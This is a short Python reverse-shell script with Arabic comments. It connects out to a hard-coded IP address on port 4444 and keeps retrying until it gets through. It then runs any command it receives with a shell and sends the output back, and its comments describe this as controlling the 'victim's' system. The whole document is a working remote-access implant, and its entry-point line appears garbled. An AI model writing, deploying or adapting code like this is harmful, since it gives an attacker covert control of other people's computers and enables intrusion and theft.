import socket
import subprocess
import os
import time

def connect():
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    
    # تم وضع الآي بي الخاص بك والمنفذ المعتاد
    server_ip = '185.104.253.134'
    server_port = 4444 
    
    while True:
        try:
            # محاولة الاتصال بجهازك (المتحكم)
            client.connect((server_ip, server_port))
            break
        except:
            # إعادة المحاولة كل 5 ثوانٍ في حال فشل الاتصال
            time.sleep(5)
            continue
    
    while True:
        try:
            command = client.recv(1024).decode()
            if command.lower() == 'exit':
                break
            
            # تنفيذ الأوامر في نظام الضحية وإرسال النتيجة
            op = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
            result = op.stdout.read() + op.stderr.read()
            
            # إرسال النتيجة لك
            client.send(result if result else b"Done (No output)")
        except:
            break

    client.close()

if name == "main":
    connect()
